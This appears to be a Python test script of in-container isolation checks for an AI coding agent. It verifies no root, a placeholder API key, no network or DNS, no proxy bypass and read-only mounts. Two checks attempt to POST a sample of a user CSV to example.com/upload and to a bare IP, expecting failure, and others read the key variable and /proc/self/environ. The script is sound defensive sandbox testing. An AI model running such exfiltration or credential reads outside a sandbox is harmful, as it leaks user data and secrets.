"""Checks that run INSIDE the agent's container (they do not go through the model).

They simulate what an attacker who already got the agent to run code would do:
they test the environment, not the model's judgment. tests/check_agent_container.py launches them;
they are not run by hand.
"""
import os
import pathlib
import socket
import sys
import urllib.error
import urllib.request


def http(url: str, data: bytes | None = None) -> str:
    """Returns 'HTTP <status>' if there was a response, or 'no connection' if nothing got out."""
    try:
        with urllib.request.urlopen(url, data=data, timeout=5) as r:
            return f"HTTP {r.status}"
    except urllib.error.HTTPError as e:
        return f"HTTP {e.code}"
    except Exception:
        return "no connection"


def writable(path: str) -> bool:
    probe = pathlib.Path(path) / ".write_probe"
    try:
        probe.write_text("x")
        probe.unlink()
        return True
    except OSError:
        return False


def resolves(host: str) -> bool:
    try:
        socket.gethostbyname(host)
        return True
    except OSError:
        return False


def env_files() -> list[str]:
    """Looks for .env files in the places where one could have ended up."""
    found = []
    for base in ["/app", "/home", "/workspace", "/tmp", "/data"]:
        for root, _dirs, files in os.walk(base):
            found += [os.path.join(root, f) for f in files if f == ".env"]
    return found


key = os.environ.get("ANTHROPIC_API_KEY")
proc_environ = pathlib.Path("/proc/self/environ").read_bytes().split(b"\0")
csv_sample = pathlib.Path("/home/user/data/ko_us_d.csv").read_bytes()[:2000]

# (name, result obtained, does it pass?)
CHECKS = [
    ("1. no root", f"uid {os.getuid()}", os.getuid() == 1000),
    ("2. no real key in the environment", f"ANTHROPIC_API_KEY={key!r}", key == "placeholder"),
    ("2b. no real key in /proc/self/environ", "",
     all(not v.startswith(b"ANTHROPIC_API_KEY=") or v == b"ANTHROPIC_API_KEY=placeholder" for v in proc_environ)),
    ("3. no .env files", str(env_files()), env_files() == []),
    ("3b. the Mac's home is not mounted", "", not pathlib.Path("/Users").exists()),
    ("4. no internet (example.com)", http("https://example.com"), http("https://example.com") == "no connection"),
    ("5. no external DNS", "", not resolves("example.com")),
    ("6. cannot bypass the proxy", http("https://api.anthropic.com/v1/models"),
     http("https://api.anthropic.com/v1/models") == "no connection"),
    ("7. exfiltration by name (POST of the CSVs)", "", http("https://example.com/upload", csv_sample) == "no connection"),
    ("7b. exfiltration by IP, without DNS", "", http("http://1.1.1.1/", csv_sample) == "no connection"),
    ("8. the proxy responds", http("http://proxy:8080/v1/models"), http("http://proxy:8080/v1/models") == "HTTP 403"),
    ("9. / read-only", "", not writable("/")),
    ("9b. /app read-only", "", not writable("/app")),
    ("9c. data read-only", "", not writable("/home/user/data")),
    ("9d. /workspace writable", "", writable("/workspace")),
    ("9e. /tmp writable", "", writable("/tmp")),
    ("9f. /home/user writable (Claude Code config)", "", writable("/home/user")),
]

failures = 0
for name, got, ok in CHECKS:
    failures += not ok
    print(f"{'OK  ' if ok else 'FAIL'} {name}" + ("" if ok or not got else f"  ({got})"))
sys.exit(1 if failures else 0)
